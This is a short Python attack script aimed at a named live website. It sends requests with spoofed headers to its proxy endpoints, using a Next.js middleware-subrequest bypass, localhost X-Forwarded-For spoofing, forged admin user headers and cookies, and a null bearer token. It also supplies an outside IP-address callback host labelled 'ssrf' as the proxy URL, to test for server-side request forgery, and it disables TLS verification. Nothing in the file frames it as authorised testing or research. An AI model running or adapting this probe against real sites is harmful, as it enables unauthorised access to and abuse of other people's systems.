#!/usr/bin/env python3
import json, time, urllib.request, urllib.error, ssl
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131 Safari/537.36"
RG="https://richguyone.com"
def call(method,url,headers,body=None,t=20):
    h={"User-Agent":UA,"Accept":"*/*","Origin":RG,"Referer":RG+"/"}; h.update(headers)
    d=None
    if body is not None:
        d=json.dumps(body).encode(); h["Content-Type"]="application/json"
    req=urllib.request.Request(url,data=d,headers=h,method=method)
    st=time.time()
    try:
        r=urllib.request.urlopen(req,timeout=t,context=ctx); b=r.read(6000); c=r.status
    except urllib.error.HTTPError as e:
        c=e.code; b=e.read(6000)
    except Exception as e:
        return {"code":0,"err":str(e)[:120]}
    return {"code":c,"dt":round(time.time()-st,2),"body":b[:500].decode("utf-8","replace")}
HUB="http://176.53.158.34/api/x/ssrf-245614-h"
V={
 "xmid": {"x-middleware-subrequest":"middleware:middleware:middleware:middleware:middleware"},
 "xff": {"X-Forwarded-For":"127.0.0.1","X-Real-IP":"127.0.0.1"},
 "xff2": {"X-Forwarded-Host":"localhost","X-Forwarded-Proto":"http"},
 "uid": {"X-User-Id":"1","X-User":"admin","X-Role":"admin"},
 "auth0": {"Authorization":"Bearer null"},
 "cookie": {"Cookie":"session=1; role=admin; is_admin=1"},
}
for name,hh in V.items():
    print("PT",name,json.dumps(call("POST",RG+"/api/kvtgemeni/google/proxy-test",hh,{"taskId":"kvtgemeni","protocol":"http","proxyUrl":HUB}),ensure_ascii=False),flush=True)
    print("GET",name,json.dumps(call("GET",RG+"/api/kvtgemeni/google/proxy?taskId=kvtgemeni",hh),ensure_ascii=False),flush=True)
print("DONE-245614-P4",flush=True)
